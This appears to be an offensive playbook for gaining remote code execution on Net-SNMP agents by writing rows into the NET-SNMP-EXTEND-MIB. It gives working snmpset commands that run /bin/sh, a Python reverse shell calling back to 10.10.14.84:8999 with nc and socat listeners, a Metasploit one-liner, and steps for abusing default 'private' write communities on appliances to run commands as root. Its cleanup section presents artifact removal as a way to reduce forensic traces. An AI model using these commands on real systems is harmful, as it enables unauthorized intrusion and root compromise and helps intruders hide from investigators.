## SNMP RCE via NET-SNMP-EXTEND-MIB

**When to use:** Target runs Net-SNMP (snmpd) and you hold a community string or SNMPv3 user with **write** access to the extend tree (`NET-SNMP-EXTEND-MIB::nsExtendObjects`, OID subtree `1.3.6.1.4.1.8072.1.3.2`), or the target already exposes an extend row whose wrapper reads a file you can write.

Preconditions:
- `snmpd` built with Net-SNMP extend support (`nsExtendObjects` readable).
- Credentials with RW rights to `1.3.6.1.4.1.8072.1.3.2` — classic device defaults are `public` (RO) / `private` (RW); SNMPv3 needs an authPriv user with write access.
- Local MIBs loaded (`snmp-mibs-downloader` / `snmp-mibs-packages`) so the symbolic names resolve, otherwise use numeric OIDs.
- Target binary path exists and is executable by the snmpd user.

Tooling prerequisites (attacker side):

```
sudo apt install snmp snmp-mibs-downloader rlwrap -y
git clone https://github.com/mxrch/snmp-shell
cd snmp-shell
sudo python3 -m pip install -r requirements.txt
```

---

## Triage: Enumerate Existing Extend Entries

**When to use:** Always first — you may find a pre-existing extend row that already executes something useful (or something that runs as root).

```
snmpwalk -v2c -c <community> <target> NET-SNMP-EXTEND-MIB::nsExtendObjects
snmpwalk -v2c -c <community> <target> NET-SNMP-EXTEND-MIB::nsExtendOutput1Table
```

Read back per row:

| Object | Meaning |
|---|---|
| `nsExtendCommand` | Absolute path executed |
| `nsExtendArgs` | Arguments passed to it |
| `nsExtendOutput1Line` / `nsExtendOutputFull` | stdout of execution |
| `nsExtendResult` | Exit code (0–255) |
| `nsExtendStatus` | `active` / `destroy` |
| `nsExtendRunType` | `run-on-read` (default) or `run-on-set` |
| `nsExtendCacheTime` | Seconds output is cached (default 5) |

Fallback numeric walk if the MIB is missing locally:

```
snmpwalk -v2c -c <community> <target> 1.3.6.1.4.1.8072.1.3.2
```

---

## Abusing an Existing Extension with a Writable Local Input

**When to use:** The MIB is read-only, but an existing extend row runs a wrapper (script/binary) that reads or executes a file from a local directory you can write.

Actions:
1. Record the exact `nsExtendCommand` and `nsExtendArgs` of every pre-existing row — you need the literal wrapper path and how it selects its input file.
2. Determine the wrapper's file-selection rule (fixed path, glob, directory listing, symlink following, cache file).
3. Check mode bits and ACLs on the target directory, its parent, and the file itself (`namei -l /path/to/file`, `getfacl`, `ls -ld`).
4. Identify the effective identity of `snmpd` and of the wrapper (`ps -eo user,group,args | grep snmpd`, check systemd unit `User=`).
5. Check mandatory access control (SELinux `ls -Z`, AppArmor profiles).
6. Confirm the wrapper is *not* invoked during passive enumeration — reading the output objects triggers execution.

Preconditions for success: you can write the file the wrapper consumes **and** the wrapper must search/execute it (exec bit + directory traversal on every parent), and the wrapper must not sanitize or chroot.

```bash
ls -ld /var/lib/snmp /var/lib/snmp/scripts
getfacl /var/lib/snmp/scripts
namei -l /var/lib/snmp/scripts/hook.sh
ls -Z /var/lib/snmp/scripts/hook.sh
```

---

## Creating an Extension Row (run-on-read)

**When to use:** RW access to `nsExtendObjects` exists. The row executes on the next **read** of its output objects.

Actions:
1. Pick a short row name — it becomes the table index and consumes writable-string budget.
2. Set `nsExtendStatus` to `createAndGo`, `nsExtendCommand` to the absolute path, `nsExtendArgs` to the argument string.
3. Trigger by reading the output object (`snmpget ... nsExtendOutputFull."<name>"`), not by walking (a walk of the table also executes every row).

```
snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c <community> <target> \
'nsExtendStatus."evilcommand"' = createAndGo \
'nsExtendCommand."evilcommand"' = /bin/echo \
'nsExtendArgs."evilcommand"' = 'hello world'
```

---

## Shell via run-on-read

**When to use:** You want an interactive-ish shell; pass the real payload in `nsExtendArgs` and let `/bin/sh` interpret it.

```
snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c <community> <target> \
'nsExtendStatus."id"' = createAndGo \
'nsExtendCommand."id"' = /bin/sh \
'nsExtendArgs."id"' = '-c id'

snmpget -v2c -c <community> <target> NET-SNMP-EXTEND-MIB::nsExtendOutputFull."id"
snmpget -v2c -c <community> <target> NET-SNMP-EXTEND-MIB::nsExtendResult."id"
```

`nsExtendResult` is a quick confirmation (0 = success) but only distinguishes 0–255.

---

## run-on-set Execution

**When to use:** You do not want the command to fire on every read of the output objects (e.g. another scanner is walking the tree, or you want a single deterministic execution).

Actions:
1. Create the row with `nsExtendRunType."<name>"` = `run-on-set` — the command runs during the `snmpset` write itself.
2. Switch back to `run-command` afterwards to avoid re-triggering on later reads.

```
snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c <community> <target> \
'nsExtendStatus."oneshot"' = createAndGo \
'nsExtendCommand."oneshot"' = /bin/sh \
'nsExtendArgs."oneshot"' = '-c id > /tmp/snmp_id' \
'nsExtendRunType."oneshot"' = run-on-set

snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c <community> <target> \
'nsExtendRunType."oneshot"' = run-command
```

---

## Cache and Row Lifetime

**When to use:** Output must be re-read, or artifacts must be understood across agent restarts.

| Behavior | Value |
|---|---|
| Output cache window | 5 seconds default (`nsExtendCacheTime`) |
| Rows created over SNMP | volatile — gone after agent restart |
| Rows from `snmpd.conf` `extend` directive | permanent |
| `nsExtendCacheTime` = `-1` | caching disabled — every output read re-executes |

```
snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c <community> <target> \
'nsExtendCacheTime."oneshot"' = -1
```

Warning: with cache disabled, each individual output object read (e.g. `nsExtendOutput1Line` and `nsExtendOutputFull` separately) triggers a fresh execution.

---

## Reverse Shell Payload

**When to use:** You want outbound control of the host from the snmpd process.

Prerequisites: listener on your side (`nc -lvnp 8999` or `socat TCP-LISTEN:8999,fork EXEC:/bin/sh`), and outbound connectivity from the target.

```
snmpset -m +NET-SNMP-EXTEND-MIB -v 2c -c <community> <target> 'nsExtendStatus."command10"' = createAndGo 'nsExtendCommand."command10"' = /usr/bin/python3.6 'nsExtendArgs."command10"' = '-c "import sys,socket,os,pty;s=socket.socket();s.connect((\"10.10.14.84\",8999));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"/bin/sh\")"'
```

Adjust the interpreter path to what exists on the target (`/usr/bin/python3`, `/bin/bash`).

---

## SNMP Shell Client (snmp-shell)

**When to use:** Writable string length is the limiting factor for long payloads (e.g. an SSH public key) and you want an interactive session.

Actions:
1. Install deps and clone (see prerequisites block above).
2. Run the interactive client against the target with the RW community.
3. For long payloads, use the bundled `legacy.py` helper instead of stuffing the whole payload into `nsExtendArgs`.

```
rlwrap python3 shell.py -c
```

---

## Metasploit Automation

**When to use:** You want the create/trigger/delete sequence handled and artifact cleanup performed by a known-good module.

Module: `exploit/linux/snmp/net_snmpd_rw_access` — stages through writable extend objects when the target's `snmpd.conf` permits it.

```
msfconsole -q -x 'use exploit/linux/snmp/net_snmpd_rw_access; set RHOSTS <target>; set COMMUNITY <community>; run'
```

Precondition: the module needs RW SNMP access plus an extend-capable `snmpd`; it will not bypass read-only configs.

---

## Cleanup

**When to use:** Always, after execution, to reduce forensic artifacts on the agent.

```
snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c <community> <target> \
'nsExtendStatus."oneshot"' = destroy
```

Then confirm the row is gone and remove any files you wrote:

```
snmpwalk -v2c -c <community> <target> NET-SNMP-EXTEND-MIB::nsExtendObjects
rm -f /tmp/snmp_id
```

Volatile rows also disappear on the next `snmpd` restart.

---

## Embedded-Device Variant: Default RW Communities

**When to use:** Target is an appliance (printers, MFPs, routers) that ships SNMP with a known-default RO/RW pair and no write restriction.

Typical pattern: `public` = read-only, `private` = read-write.

```
snmpwalk -v2c -c private <target> NET-SNMP-EXTEND-MIB::nsExtendObjects
```

Actions:
1. Probe `private` for RW on the extend tree.
2. If RW, use the create-and-trigger flow above to run `/bin/sh -c id`.
3. Expect root execution on many appliances — the SNMP service commonly runs as root.

Preconditions/notes: only applies where the vendor left defaults unchanged and the agent runs as root; patched firmware may restrict `nsExtendObjects` or run `snmpd` as an unprivileged user. Check `nsExtendResult` for `Permission denied` and confirm the effective identity before assuming root.

---

## SNMPv3 Write Access

**When to use:** The target has SNMPv3 only, or you want to avoid community strings in network captures.

```
snmpwalk -v3 -u <user> -l authPriv -a SHA -A <authpass> -x AES -X <privpass> <target> NET-SNMP-EXTEND-MIB::nsExtendObjects
```

Swap `-v2c -c <community>` for the above flags in every `snmpset`/`snmpget`/`snmpwalk` command. The user must be in the config's `rouser`/write group with `rwuser`/`rwcommunity` authorization.

---

## Verification Checklist

| Check | Command |
|---|---|
| Extend tree exposed | `snmpwalk -v2c -c <community> <target> 1.3.6.1.4.1.8072.1.3.2` |
| Row created | `snmpget ... nsExtendStatus."<name>"` |
| Command path recorded | `snmpget ... nsExtendCommand."<name>"` |
| Execution happened | `snmpget ... nsExtendResult."<name>"` (0 = success) |
| Output captured | `snmpget ... nsExtendOutputFull."<name>"` |
| Artifact removed | `snmpset ... nsExtendStatus."<name>" = destroy` |
